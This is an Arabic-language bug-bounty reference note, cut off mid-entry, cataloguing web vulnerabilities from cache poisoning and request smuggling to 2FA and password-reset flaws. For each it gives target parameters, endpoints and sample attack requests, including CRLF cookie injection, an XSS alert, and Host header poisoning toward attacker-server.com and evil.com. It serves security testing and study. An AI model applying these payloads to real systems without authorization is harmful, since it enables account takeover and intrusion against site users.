> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[0000x/README|🎯 0000x المسارات التنفيذية]] / [[0000x/save|🧠 save (المشاهد البصرية)]] / [[0000x/bugs0xs|🐞 فهرس جميع الثغرات (bugs0xs)]]

---

# 🧠 `save2.md` — قاموس الثغرات الشامل: التعريف، أين تجدها بالتفصيل الممل، وبصمات الـ Request والـ Response

> **دليل الصائد الميداني الكامل (Full Hunting Scope & Locations Guide):**  
> هذا الملف صُمم ليكون **مرجعك التشغيلي الأساسي أثناء فحص أي موقع أو API**.  
> تم توسيع قسم **"🎯 أين تجدها في الموقع والتطبيقات بالتفصيل؟"** ليشمل:
> 1. **الميزات والوظائف الحقيقية في أي موقع (Features & Workflows)**.
> 2. **أسماء المعاملات الحقيقية بالضبط (Exact Parameter Names)**.
> 3. **المسارات ونقاط النهاية الشهيرة (Common Endpoints & Paths)**.
> 4. **البيئة المعمارية ونوع التقنيات (Target Architecture & Tech Stack)**.
> 5. **بصمة الـ Request والـ Response** حتى لا يفوتك أي طلب يمر في Burp Suite!

---

## 1️⃣ 🌐 ثغرات البنية التحتية، البروكسي، والكاش (Edge, Proxy & Cache)

### 1. Path Normalization & Parser Logic (`..;/` & `static../`)
* **📖 التعريف**: اختلاف قراءة وتطبيع المسارات بين البروكسي الأمامي (Nginx / Cloudflare / AWS ALB) وخادم التطبيق الخلفي (Java Tomcat / Spring Boot). البروكسي يظن أنك تطلب ملفاً عادياً بينما السيرفر الداخلي يفسر الفاصلة المنقوطة `..;/` كرجوع للمجلد الأب، متجاوزاً قواعد الحظر.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: لوحات الإدارة المحجوبة، واجهات الـ API الداخلية غير الموثقة، مسارات المراقبة ومقاييس النظام (Metrics & Actuators)، مسارات الـ Swagger و API Docs.
  * **المسارات والـ Endpoints**: `/admin`, `/administrator`, `/api/internal/*`, `/actuator/env`, `/actuator/heapdump`, `/actuator/gateway/routes`, `/manage/*`, `/console/*`, `/swagger-ui/index.html`.
  * **التقنيات المستهدفة**: خوادم Java (Spring Framework, Apache Tomcat, Jetty, WebLogic) الموضوعة خلف Nginx أو HAProxy أو Apache كـ Reverse Proxy.
  * **كيف تطبقها؟**: أضف `..;/` قبل المسار المحجوب أو بعد مسار مسموح به، مثلاً: `/api/public/..;/admin` أو `/v1/..;/actuator/env` أو `/static/..;/manage`.
* **📡 في الـ Request**: `GET /api/v1/..;/admin/users HTTP/1.1` أو `GET /public/static../admin HTTP/1.1`.
* **📥 في الـ Response**: تحول كود الرد من `403 Forbidden` أو `401 Unauthorized` إلى `200 OK`، وظهور لوحة الإدارة أو بيانات Spring Actuator الحساسة!
* **🔗 رابط الملف**: [[01-reconnaissance/browser-engine-and-url-tricks|🦊 أسرار المتصفح وخدعة ..;/]]

---

### 2. Reverse Proxy Hop-by-Hop Headers
* **📖 التعريف**: معيار HTTP/1.1 يسمح للعميل بتحديد ترويسات داخل ترويسة `Connection:` ليقوم البروكسي بحذفها تلقائياً قبل تمرير الطلب للخادم الخلفي، مما يتيح حذف ترويسات أمان يضعها البروكسي لتقييد وصولك.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: مسارات محجوبة بقيد IP مخصص (IP Whitelisting)، بوابات تعتمد على تسجيل الدخول الموحد (SSO) حيث يضيف البروكسي هوية المستخدم، وأنظمة الحظر الجغرافي (Geo-blocking).
  * **الترويسات المستهدفة للحذف**: `X-Forwarded-For`, `X-Real-IP`, `X-Forwarded-Host`, `X-Authenticated-User`, `X-User-Role`, `X-Client-Verify`, `CF-Connecting-IP`, `True-Client-IP`.
  * **التقنيات المستهدفة**: البنى التحتية متعددة الطبقات (Load Balancer ⬅️ Reverse Proxy Nginx/HAProxy ⬅️ Backend App).
* **📡 في الـ Request**: إرسال ترويسة `Connection: close, X-Forwarded-For` أو `Connection: keep-alive, X-Authenticated-User, X-Forwarded-Proto`.
* **📥 في الـ Response**: إزالة الحظر ودخول الصفحة فجأة (`403` ⬅️ `200`)، أو إرباك خادم الكاش ليعيد توليد الصفحة بدون فلاتر!
* **🔗 رابط الملف**: [[02-edge-and-infrastructure/01-reverse-proxy-hop-by-hop-headers|01-reverse-proxy-hop-by-hop-headers]]

---

### 3. Web Cache Poisoning
* **📖 التعريف**: التلاعب بترويسة "غير مفتاحية" (Unkeyed Header) - أي ترويسة لا يعتمد عليها الكاش لتمييز الزوار - تنعكس قيمتها في الصفحة، فيحفظ خادم الـ CDN نسختك الملغمة برابط خبيث ويقدمها لكل زوار الموقع.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: الصفحات الرئيسية للمواقع، صفحات المقالات والمدونات، مسارات تحميل ملفات الـ JavaScript والـ CSS المشتركة، صفحات استعادة كلمة المرور، والمواقع متعددة اللغات.
  * **الترويسات غير المفتاحية (Unkeyed Headers)**: `X-Forwarded-Host: evil.com`, `X-Host: evil.com`, `X-Forwarded-Scheme: http`, `X-Original-URL: /poison`, `X-Rewrite-URL: /poison`, `Fastly-Client-IP`, `True-Client-IP`.
  * **التقنيات المستهدفة**: شبكات التوزيع السحابية (Cloudflare, Akamai, Fastly, CloudFront, Varnish Cache, Apache Traffic Server).
* **📡 في الـ Request**: إضافة `X-Forwarded-Host: evil.com` أو باراميتر وهمي للتجربة `GET /?cb=1234 HTTP/1.1` مع ترويسة التسميم.
* **📥 في الـ Response**: ظهور ترويسة `X-Cache: HIT` أو `CF-Cache-Status: HIT`، وانعكاس `evil.com` داخل كود الصفحة كمسار لملف جافاسكريبت `<script src="https://evil.com/app.js">`!
* **🔗 رابط الملف**: [[02-edge-and-infrastructure/02-web-cache-poisoning|02-web-cache-poisoning]]

---

### 4. Web Cache Deception
* **📖 التعريف**: خداع خادم الكاش (CDN) ليحفظ استجابة صفحة ديناميكية خاصة بحساب مستخدم (تحتوي على اسمه وإيميله وتوكناته) ظناً منه أنها ملف ثابت عام (مثل صورة أو ملف CSS) بسبب إضافة امتداد ثابت وهمي في نهاية المسار.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: لوحة تحكم المستخدم الشخصية، صفحات الملف الشخصي (`/profile`)، إعدادات الحساب (`/settings`)، سجل الفواتير والمحفظة (`/billing`)، وواجهات الـ API الخاصة بالحساب الحالي (`/api/me`, `/api/user`).
  * **المسارات والأنماط**: إضافة امتداد مثل `.css`, `.js`, `.jpg`, `.png`, `.svg`, `.ico` في نهاية المسار:
    * `GET /account/settings/test.css`
    * `GET /api/v1/user/profile;.css`
    * `GET /my-account/orders.js`
  * **التقنيات المستهدفة**: المواقع المربوطة بـ Cloudflare أو Akamai حيث تكون قواعد الكاش مبرمجة على: *"أي رابط ينتهي بـ .css قم بتخزينه لمدة 24 ساعة للجميع"*.
* **📡 في الـ Request**: `GET /api/me/details.css HTTP/1.1` مع كوكي حسابك.
* **📥 في الـ Response**: استجابة `200 OK` وترويسة `X-Cache: HIT` أو `CF-Cache-Status: HIT`. عندما تنسخ نفس الرابط وتفتحه في متصفح خفي (Incognito بدون كوكيز)، تجد بيانات حسابك معروضة أمامك بالكامل!
* **🔗 رابط الملف**: [[02-edge-and-infrastructure/03-web-cache-deception|03-web-cache-deception]]

---

### 5. HTTP Request Smuggling (CL.TE & TE.CL)
* **📖 التعريف**: استغلال التباين بين الخادم الأمامي (Front-end Proxy) والخادم الخلفي (Back-end) في تحديد نهاية جسم الطلب عبر تضارب ترويستي `Content-Length` و `Transfer-Encoding: chunked`.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: البنى التحتية الكبرى، أنظمة التجارة الإلكترونية، المواقع البنكية، والمواقع التي تفصل بين البروكسي وخوادم التطبيقات الداخلية.
  * **البيئات المعمارية المستهدفة**:
    * **CL.TE**: البروكسي الأمامي يستخدم `Content-Length` والخادم الخلفي يستخدم `Transfer-Encoding`.
    * **TE.CL**: البروكسي الأمامي يستخدم `Transfer-Encoding` والخادم الخلفي يستخدم `Content-Length`.
    * **TE.TE**: كلا السيرفرين يدعمان `Transfer-Encoding` لكن أحدهما يمكن خداعه بتمويه الترويسة مثل `Transfer-Encoding: xchunked` أو مسافة قبل النقطتين.
* **📡 في الـ Request**: طلب POST يحتوي على الترويستين معاً مع تضارب في حساب أطوال البيانات المحقونة في الـ Chunks.
* **📥 في الـ Response**: تأخر غير طبيعي بالاستجابة (Timeout)، أو قيام السيرفر بالرد عليك باستجابة تخص طلباً أرسله مستخدم آخر، أو استجابات `404` غير متوقعة عند تكرار إرسال الطلبات العادية.
* **🔗 رابط الملف**: [[02-edge-and-infrastructure/04-http-request-smuggling|04-http-request-smuggling]]

---

### 6. Subdomain Takeover
* **📖 التعريف**: إشارة سجل DNS من نوع CNAME خاص بنطاق فرعي للمؤسسة إلى خدمة استضافة سحابية خارجية تم إيقافها أو حذفها من طرف صاحبها، مما يسمح لأي شخص بإعادة تسجيل نفس المعرف على تلك المنصة والاستيلاء على النطاق بالكامل.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: النطاقات الفرعية القديمة للمؤسسة المستخرجة بأدوات مثل `subfinder` و `subzy`، الحملات التسويقية المنتهية، مواقع الدعم والمدونات القديمة.
  * **الخدمات السحابية الأكثر إصابة**:
    * **AWS S3**: مسار الحاوية محذوف (`NoSuchBucket`).
    * **GitHub Pages**: الإشارة لـ `username.github.io` (`There isn't a GitHub Pages site here`).
    * **Heroku**: التطبيق محذوف (`No such app`).
    * **Microsoft Azure**: موقع App Service محذوف (`404 Web Site not found`).
    * **Shopify / WordPress / Ghost / Readme.io / Zendesk / HelpScout / Pantheonsite**.
* **📡 في الـ Request**: فحص سجلات DNS: `dig CNAME sub.target.com`، ثم طلب الرابط عبر `curl -I https://sub.target.com`.
* **📥 في الـ Response**: رسائل الأخطاء المعروفة للمنصات السحابية: `NoSuchBucket`, `Domain not mapped`, `There is no such app`, `Unrecognized domain`.
* **🔗 رابط الملف**: [[02-edge-and-infrastructure/05-subdomain-takeover|05-subdomain-takeover]]

---

### 7. CRLF Injection & HTTP Response Splitting
* **📖 التعريف**: تمرير محارف كسر السطر (`\r\n` أو `%0d%0a`) في مدخلات المستخدم التي يعكسها السيرفر داخل ترويسات الاستجابة، مما يمكن المهاجم من إنشاء ترويسات جديدة من اختياره أو كتابة جسم استجابة كامل لتشغيل XSS.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: روابط إعادة التوجيه بعد تسجيل الدخول والخروج، دوال تغيير لغة الموقع أو البلد التي تضع كوكي في الاستجابة، ميزات مشاركة الروابط، وأزرار التحويل الخارجية.
  * **أسماء المعاملات المستهدفة**: `?redirect=`, `?url=`, `?next=`, `?returnTo=`, `?goto=`, `?lang=`, `?locale=`, `?country=`, `?cookie=`.
* **📡 في الـ Request**: إرسال حمولة تكسر الترويسة:
  * لزرع كوكي: `?redirect=https://target.com%0d%0aSet-Cookie:admin=1;Path=/;Domain=target.com`
  * لتنفيذ XSS: `?url=%0d%0a%0d%0a<script>alert(origin)</script>`
* **📥 في الـ Response**: ظهور ترويسة `Set-Cookie` إضافية تم حقنها بنجاح في رد السيرفر، أو كسر ترويسات HTTP وظهور كود HTML في جسم الرد!
* **🔗 رابط الملف**: [[02-edge-and-infrastructure/06-crlf-injection|06-crlf-injection]]

---

## 2️⃣ 🔐 ثغرات المصادقة، الجلسات، والتوكنات (Authentication & Sessions)

### 8. Role Parameter Tampering in Registration
* **📖 التعريف**: قيام السيرفر بقبول خصائص صلاحية الحساب مباشرة من بيانات طلب التسجيل الذي يرسله العميل وتطبيقها في قاعدة البيانات دون تقييد.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: شاشات إنشاء حساب جديد، تسجيل الفرق والشركات في برامج الـ SaaS، نماذج التسجيل التجريبي (`Sign up for free trial`).
  * **المسارات والـ Endpoints**: `/api/v1/auth/register`, `/api/v1/users`, `/signup`, `/api/registration`, `/api/tenant/create`.
  * **أسماء الحقول والمعاملات**: `"role":"admin"`, `"roles":["admin"]`, `"is_admin":true`, `"account_type":"superuser"`, `"isAdmin":1`, `"permissions":["*"]`, `"tier":"enterprise"`, `"group_id":1`.
* **📡 في الـ Request**: إضافة الحقول الإدارية داخل جسم الـ JSON في طلب التسجيل:
  ```json
  {"email":"user@test.com", "password":"Password123!", "role":"admin", "is_admin":true}
  ```
* **📥 في الـ Response**: استجابة `201 Created` أو `200 OK` تحتوي على كائن المستخدم وفيه `"role": "admin"`!
* **🔗 رابط الملف**: [[03-authentication-workflow/01-registration/role-parameter-tampering|role-parameter-tampering]]

---

### 9. Email Verification Bypass
* **📖 التعريف**: إمكانية تجاوز خطوة تأكيد البريد الإلكتروني والوصول لكامل مميزات التطبيق دون امتلاك البريد الفعلي، أو تغيير البريد لاحقاً دون إعادة التحقق.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: المنصات التي تشترط النقر على رابط البريد قبل الدخول، ميزة "تعديل البريد الإلكتروني" في صفحة الملف الشخصي، وإعادة إرسال رسالة التفعيل.
  * **المسارات والـ Endpoints**: `/api/user/verify-email`, `/api/v1/auth/resend-verification`, `/api/profile/update-email`, `/dashboard`.
  * **الحيل المستهدفة**:
    * طلب المسارات الداخلية المحمية مباشرة فور التسجيل: `GET /dashboard`, `GET /api/projects`.
    * تعديل خاصية التحقق في طلب التسجيل: `"email_verified": true`, `"is_verified": true`.
    * استخدام توكن التفعيل الصادر لحساب بريدك الحقيقي لتفعيل حساب آخر مسجل بإيميل الضحية!
* **📡 في الـ Request**: `POST /api/user/verify` مع باراميتر `{"email":"victim@target.com", "token":"TOKEN_OF_ATTACKER"}`.
* **📥 في الـ Response**: قبول السيرفر لتوكن حسابك على حساب الضحية وتفعيل حسابه أو تجاوز صفحة القفل!
* **🔗 رابط الملف**: [[03-authentication-workflow/01-registration/email-verification-bypass|email-verification-bypass]]

---

### 10. Duplicate Account & Account Overwrite
* **📖 التعريف**: فشل السيرفر في التحقق الدقيق من فرادة البريد الإلكتروني، مما يسمح بتسجيل حساب جديد بنفس بريد الضحية وكتابة البيانات فوق حسابه القديم وحذف كلمة سره الأصلية.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: بوابات التسجيل التي تدمج بين التسجيل بالبريد وكلمة المرور وبين التسجيل عبر زر Social Login (Google / GitHub / LinkedIn).
  * **السيناريوهات الميدانية**:
    * التسجيل ببريد الضحية مع مسافة زائدة في البداية أو النهاية: ` victim@target.com` أو `victim@target.com `.
    * إنشاء حساب عبر Google OAuth بنفس إيميل حساب موجود مسبقاً مسجل بكلمة سر تقليدية، فيقوم السيرفر بدمج الحسابين ومسح كلمة السر القديمة.
* **📡 في الـ Request**: `POST /api/register` مع بريد `victim@target.com ` (مع مسافة) وباسورد من اختيارك.
* **📥 في الـ Response**: نجاح التسجيل واستبدال حساب الضحية بالكامل أو التمكن من الدخول لحسابه بالباسورد الجديد!
* **🔗 رابط الملف**: [[03-authentication-workflow/01-registration/duplicate-account-tricks|duplicate-account-tricks]]

---

### 11. Unicode Case Mapping Collision
* **📖 التعريف**: استغلال طريقة تحويل حروف اليونيكود الخاصة إلى أحرف إنجليزية تقليدية (Upper-case / Lower-case Normalization) داخل كود لغة البرمجة أو قاعدة البيانات.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: نماذج التسجيل، استعادة كلمة المرور، ونظام تسجيل الدخول بأسماء المستخدمين أو الإيميلات.
  * **أشهر أمثلة الحروف**: الحرف التركي `ı` الصغير (Latin Small Dotless I - `\u0131`) الذي يتحول عند عمل `toUpperCase()` إلى حرف `I` الإنجليزي العادي، أو حرف `ß` الألماني الذي يتحول إلى `SS`.
  * **السيناريو**: التسجيل بـ `admın@target.com` (بالحرف التركي). عند طلب استعادة كلمة المرور، يحول السيرفر الإيميل لحروف كبيرة فيصبح `ADMIN@TARGET.COM`، فيرسل رابط استعادة حساب المدير الحقيقي إلى بريدك أنت!
* **📡 في الـ Request**: `POST /api/forgot-password` مع إرسال بريد يحتوي حرف اليونيكود: `admın@target.com`.
* **📥 في الـ Response**: استلام رابط استعادة كلمة المرور الخاص بحساب `admin@target.com` الأصلي!
* **🔗 رابط الملف**: [[03-authentication-workflow/01-registration/unicode-and-mass-assignment|unicode-and-mass-assignment]]

---

### 12. Login Brute-Force & Account Lockout Bypass
* **📖 التعريف**: غياب آليات كبح المحاولات المتكررة على صفحة تسجيل الدخول، أو إمكانية تخطي آلية قفل الحساب المؤقت بعد عدد محدد من المحاولات الفاشلة.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: شاشات تسجيل الدخول التقليدية، بوابات دخول الإدارة المنفصلة (`/admin/login`)، واجهات تسجيل دخول الـ API المخصصة للموبايل (`/api/v1/mobile/login`).
  * **المسارات الشهيرة**: `/login`, `/api/auth/login`, `/api/v1/sessions`, `/admin/login`, `/oauth/token`.
  * **طرق التجاوز الميدانية**:
    * التخمين على واجهات الموبايل أو الـ API بدلاً من الواجهة الرئيسية (كثيراً ما ينسى المطورون وضع حظر عليها).
    * إرسال مصفوفة من كلمات السر في طلب JSON واحد: `{"username":"admin", "password":["pass1", "pass2", "pass3"]}`.
    * تدوير حسابات مستخدمين متعددين بكلمة سر واحدة شهيرة (`Password Spraying`) لتفادي قفل حساب واحد.
* **📡 في الـ Request**: إرسال طلبات POST متتالية لقائمة كلمات مرور عبر Burp Intruder.
* **📥 في الـ Response**: استمرار السيرفر في إرجاع `401 Unauthorized` دون التحول لـ `429 Too Many Requests` أو رسالة قفل الحساب، حتى تظهر استجابة `200 OK` للباسورد الصحيح.
* **🔗 رابط الملف**: [[03-authentication-workflow/02-login-and-sessions/login-bruteforce-and-lockout|login-bruteforce-and-lockout]]

---

### 13. Rate Limit Bypasses
* **📖 التعريف**: خداع خوارزميات تحديد معدل الطلبات (Rate Limiting) عبر التلاعب بترويسات المصدر أو مسار الطلب ليظن السيرفر أن الطلبات تأتي من مستخدمين مختلفين.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: تسجيل الدخول، إرسال رسائل SMS برمز OTP، نماذج استعادة كلمة المرور، كوبونات الخصم، ونماذج الاتصال والدعم.
  * **الترويسات التي يعتمد عليها السيرفر لحساب الـ IP**:
    * `X-Forwarded-For: 127.0.0.1` (وتغييره: `127.0.0.2`, `127.0.0.3` مع كل طلب)
    * `X-Real-IP`, `Client-IP`, `X-Originating-IP`, `CF-Connecting-IP`, `True-Client-IP`
  * **التلاعب بالمسار (Path Obfuscation)**:
    * `/api/v1/login` ⬅️ `/api/v1/login/` ⬅️ `/api/v1/Login` ⬅️ `/api/v1/login.json` ⬅️ `/api/v1/login?id=1`
* **📡 في الـ Request**: إضافة `X-Forwarded-For: §random_ip§` داخل Burp Intruder وتغييره في كل محاولة.
* **📥 في الـ Response**: إعادة السيرفر لتصفير عداد المحاولات واستمرار قبول الطلبات بدون أي حظر `429`!
* **🔗 رابط الملف**: [[03-authentication-workflow/02-login-and-sessions/rate-limit-bypasses|rate-limit-bypasses]]

---

### 14. Cookie Security & Session Fixation
* **📖 التعريف**: إجبار الضحية على استخدام معرف جلسة محدد مسبقاً من قبل المهاجم (Session Fixation)، أو إهمال المطورين لوضع أعلام الحماية الأساسية (`HttpOnly`, `Secure`, `SameSite`) على كوكيز الجلسة.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: ترويسة `Set-Cookie` في ردود تسجيل الدخول، تسجيل الخروج، واستدعاءات إنشاء الجلسات.
  * **الأعلام الواجب فحصها**:
    * **`HttpOnly`**: غيابه يعني أن أي ثغرة XSS تستطيع قراءة الكوكي وسرقته فوراً عبر `document.cookie`.
    * **`Secure`**: غيابه يعني إمكانية إرسال الكوكي عبر اتصالات HTTP غير المشفرة عبر شبكات Wi-Fi العامة.
    * **`SameSite=None`**: يسمح بإرسال الكوكي مع أي طلب خارجي قادم من موقع آخر، مما يفتح الباب لثغرات **CSRF** و **CSWSH**.
  * **Session Fixation**: إرسال كوكي `PHPSESSID=attacker123` قبل تسجيل الدخول، ثم الدخول بالحساب وملاحظة هل استبدل السيرفر الكوكي أم أبقى على نفس القيمة!
* **📡 في الـ Request**: مراقبة ترويسة `Cookie: session=...` قبل وبعد تسجيل الدخول.
* **📥 في الـ Response**: فحص ترويسة `Set-Cookie` في رد السيرفر والتأكد من وجود أعلام الأمان الثلاثة.
* **🔗 رابط الملف**: [[03-authentication-workflow/02-login-and-sessions/cookie-security-and-session-fixation|cookie-security-and-session-fixation]]

---

### 15. Broken Logout & Session Timeout
* **📖 التعريف**: قيام السيرفر بمسح الكوكي من متصفح العميل فقط دون إبطاله وإلغاء صلاحيته في قاعدة بيانات الخادم أو الكاش (Redis/Memcached)، مما يجعل التوكن صالحاً للعمل للأبد إذا تم تسريبه.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: زر تسجيل الخروج (`Logout`)، ميزة "تسجيل الخروج من جميع الأجهزة"، وجلسات العمل المتروكة لفترة طويلة (Session Inactivity Timeout).
  * **المسارات والـ Endpoints**: `/logout`, `/api/auth/logout`, `/api/sessions/revoke-all`.
* **📡 في الـ Request**: التقاط كوكي أو توكن الجلسة، ثم النقر على زر Logout في المتصفح. بعد ذلك، افتح Burp Repeater وأرسل طلباً لقراءة البيانات (`GET /api/user/profile`) مستخدماً نفس الكوكي القديم.
* **📥 في الـ Response**: رد السيرفر بـ `200 OK` وعودة بيانات الحساب كاملة كأنك لم تسجل خروجك أبداً!
* **🔗 رابط الملف**: [[03-authentication-workflow/02-login-and-sessions/session-timeout-and-invalidation|session-timeout-and-invalidation]]

---

### 16. Remember-Me Token Vulnerabilities
* **📖 التعريف**: اعتماد ميزة تذكر تسجيل الدخول الدائم على كوكي مشفر بطريقة ضعيفة أو خوارزمية متوقعة يسهل فكها وتزويرها لحسابات أخرى.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: مربع الاختيار "تذكرني" (`Remember Me` / `Keep me logged in`) في شاشة تسجيل الدخول.
  * **أسماء الكوكيز المشهورة**: `remember_me`, `rmme`, `auto_login`, `remember_token`, `persist_session`.
  * **التركيبات الضعيفة الشهيرة**:
    * تشفير Base64 لتركيبة: `base64(username + ":" + md5(password))`
    * تشفير Base64 لـ: `base64(user_id + ":" + expiration_timestamp)`
* **📡 في الـ Request**: فحص قيمة كوكي `remember_me` وفك تشفيرها بمحلل Base64 أو Hash Identifier.
* **📥 في الـ Response**: بعد اكتشاف الخوارزمية، استبدال اسم المستخدم بـ `admin` وتشفير القيمة ووضعها في المتصفح والدخول فوراً كمدير!
* **🔗 رابط الملف**: [[03-authentication-workflow/02-login-and-sessions/remember-me-guide|remember-me-guide]]

---

### 17. 2FA Response Manipulation
* **📖 التعريف**: اعتماد التطبيق في الواجهة الأمامية (Frontend) على نص استجابة السيرفر للسماح للمستخدم بالدخول دون تحقق مستقل في الجلسة بالخلفية.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: شاشات التحقق بخطوتين (2FA) عبر رسائل SMS، البريد الإلكتروني، أو تطبيقات مثل Google Authenticator.
  * **المسارات والـ Endpoints**: `/api/v1/auth/verify-2fa`, `/api/otp/validate`, `/auth/two-factor`.
* **📡 في الـ Request**: إدخال رمز خاطئ عمداً `000000` واعتراض رد السيرفر في Burp Suite عبر خيار `Do Intercept ⬅️ Response to this request`.
* **📥 في الـ Response**:
  * استبدال كود الرد من `401 Unauthorized` أو `400 Bad Request` إلى `200 OK`.
  * استبدال نص الاستجابة من:
    ```json
    {"status":"error", "valid":false, "message":"Invalid code"}
    ```
    إلى:
    ```json
    {"status":"success", "valid":true, "message":"OK"}
    ```
  * فتح الحساب فوراً في المتصفح وتخطي كود الـ OTP!
* **🔗 رابط الملف**: [[03-authentication-workflow/03-two-factor-auth/2fa-response-status-manipulation|2fa-response-status-manipulation]]

---

### 18. 2FA Direct Endpoint / State Bypass
* **📖 التعريف**: قيام السيرفر بإنشاء وتفعيل جلسة تسجيل الدخول الكاملة للمستخدم فور إدخال كلمة السر الصحيحة دون اشتراط إدخال كود الـ 2FA، مما يتيح القفز للصفحة الرئيسية مباشرة.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: عمليات تسجيل الدخول متعددة المراحل حيث تكون خطوة الباسورد منفصلة عن شاشة إدخال الرمز.
  * **السيناريو**: بعد إدخال الباسورد الصحيح، يقف المتصفح في صفحة `/auth/enter-otp`. قم بنسخ رابط لوحة التحكم الداخلي `/dashboard` أو رابط الملف الشخصي `/settings` والصقه في المتصفح مباشرة واضغط Enter.
* **📡 في الـ Request**: طلب `GET /dashboard HTTP/1.1` أو استدعاء `GET /api/me` باستخدام الكوكيز التي تم استلامها بعد خطوة الباسورد الأولى.
* **📥 في الـ Response**: استجابة `200 OK` وعودة لوحة التحكم متجاوزاً خطوة الـ OTP بالكامل!
* **🔗 رابط الملف**: [[03-authentication-workflow/03-two-factor-auth/2fa-endpoint-and-state-bypass|2fa-endpoint-and-state-bypass]]

---

### 19. 2FA OTP Brute-Force & Logic Flaws
* **📖 التعريف**: غياب قيود التخمين على رمز التحقق (المكون من 4 إلى 6 أرقام فقط)، أو إمكانية استخدام رمز التحقق المرسل لحسابك الشخصي لتأكيد حساب الضحية.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: شاشات إدخال كود الـ OTP، إعادة إرسال الكود، ونقاط نهاية التحقق من الهوية.
  * **العيوب المنطقية الشهيرة**:
    * **عدم قفل المحاولات**: تجربة جميع الأرقام من `000000` إلى `999999` عبر Burp Intruder.
    * **عدم ربط الكود بالمعرف**: طلب كود لحسابك الشخصي، ثم طلب كود لحساب الضحية، ثم إدخال كود حسابك في شاشة الضحية فيقبله السيرفر!
    * **الكود الافتراضي الثابت**: تجربة أكواد المطورين الشهيرة مثل `000000`, `123456`, `999999` في بيئات الاختبار و Staging.
* **📡 في الـ Request**: `POST /api/verify-otp` مع إرسال باراميترات `{"otp": "§000000§", "user_id": 105}`.
* **📥 في الـ Response**: نجاح الدخول واستجابة `200 OK` عند الوصول للرقم الصحيح.
* **🔗 رابط الملف**: [[03-authentication-workflow/03-two-factor-auth/2fa-code-bruteforce|2fa-code-bruteforce]]

---

### 20. Password Reset Host Header Poisoning
* **📖 التعريف**: اعتماد السيرفر على ترويسة `Host` التي يرسلها المتصفح لبناء رابط استعادة كلمة المرور المرسل في البريد للضحية.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: صفحة "نسيت كلمة المرور" (`Forgot Password`) المتاحة في بوابات الدخول.
  * **المسارات والـ Endpoints**: `/forgot-password`, `/api/auth/password/reset`, `/account/recovery`.
* **📡 في الـ Request**: طلب استعادة كلمة المرور لحساب الضحية مع تعديل الترويسة في Burp:
  ```http
  POST /api/password/forgot HTTP/1.1
  Host: attacker-server.com
  X-Forwarded-Host: attacker-server.com
  
  {"email": "victim@target.com"}
  ```
* **📥 في الـ Response**: استلام الضحية بريداً رسمياً من الشركة يحتوي على زر "إعادة تعيين كلمة المرور"، لكن الرابط يشير إلى: `https://attacker-server.com/reset?token=SECRET_TOKEN`، وبمجرد نقره يصل التوكن لخادمك فوراً!
* **🔗 رابط الملف**: [[03-authentication-workflow/04-password-reset/host-header-poisoning-reset|host-header-poisoning-reset]]

---

### 21. Reset Token Leakage & Prediction
* **📖 التعريف**: تسريب توكن استعادة كلمة المرور في استجابة HTTP أو إرساله إلى خدمات إحصائيات خارجية عبر ترويسة `Referer`.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: عملية طلب استعادة كلمة المرور، أو صفحة إدخال كلمة السر الجديدة بعد النقر على الرابط.
  * **أماكن التسريب**:
    * **في الـ Response Body**: عند طلب استعادة الباسورد، يرجع الـ API التوكن في الرد ظناً من المطور أن الـ Frontend يحتاجه: `{"message":"Email sent", "token":"abc123xyz"}`!
    * **عبر ترويسة `Referer`**: صفحة إدخال الباسورد تحمّل خطوطاً أو صوراً أو سكربتات من مواقع خارجية (Google Fonts / Analytics)، فيرسل المتصفح الرابط الكامل بالتوكن إلى تلك الشركات!
* **📡 في الـ Request**: فحص استجابة طلب `POST /forgot-password`، أو مراقبة الترويسات الصادرة من صفحة الاستعادة.
* **📥 في الـ Response**: ظهور التوكن مباشرة في الاستجابة أو تسريبه في ترويسات `Referer`.
* **🔗 رابط الملف**: [[03-authentication-workflow/04-password-reset/token-leakage-and-prediction|token-leakage-and-prediction]]

---

### 22. IDOR on Password Reset Flow
* **📖 التعريف**: غياب التحقق من ارتباط توكن الاستعادة بهوية البريد الإلكتروني في الخطوة الأخيرة لتغيير كلمة المرور.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: الخطوة الأخيرة في استعادة كلمة المرور (`Confirm New Password`).
  * **المسارات والـ Endpoints**: `POST /api/v1/auth/reset-password-confirm`.
  * **السيناريو**: اطلب رابط استعادة لحسابك الشخصي واحصل على التوكن الشرعي الخاص بك. ثم في طلب تأكيد الباسورد الجديد، ضع توكن حسابك ولكن استبدل حقل البريد ببريد الضحية!
* **📡 في الـ Request**:
  ```json
  POST /api/reset-password HTTP/1.1
  {"token": "MY_VALID_TOKEN", "email": "victim@target.com", "new_password": "HackedPassword123!"}
  ```
* **📥 في الـ Response**: رد السيرفر بـ `200 Password Updated` وتغيير كلمة مرور الضحية لأن السيرفر فحص صلاحية التوكن فقط دون ربطه بالبريد!
* **🔗 رابط الملف**: [[03-authentication-workflow/04-password-reset/idor-on-reset-flow|idor-on-reset-flow]]

---

### 23. Change Password Logic Flaws
* **📖 التعريف**: إتاحة تغيير كلمة المرور من داخل إعدادات الحساب دون اشتراط إدخال كلمة المرور الحالية، أو إمكانية تمرير معرّف مستخدم آخر.
* **🎯 أين تجدها بالتفصيل؟**:
